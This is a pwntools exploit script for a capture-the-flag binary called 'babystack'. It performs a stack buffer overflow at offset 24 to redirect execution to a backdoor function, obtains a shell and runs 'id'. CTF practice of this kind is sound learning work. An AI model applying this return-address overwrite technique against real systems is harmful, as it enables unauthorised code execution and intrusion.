cd /home/kali/ctf/babystack
python3 <<'PYEOF'
from pwn import *
context(arch='amd64', os='linux', log_level='info')

elf = ELF('./babystack')

OFFSET = 24
BACKDOOR = 0x401187   # 0x401186 + 1: skip `push rbp` so rsp is 16-aligned before call system

io = process('./babystack')
io.recvuntil(b'Input: ')
io.send(b'A' * OFFSET + p64(BACKDOOR))   # exactly 32 bytes; overflow 16 bytes past buf[16]
io.sendline(b'id; echo __PWNED__')
print(io.recvuntil(b'__PWNED__', timeout=3).decode('latin-1', 'replace'))
io.interactive()
PYEOF
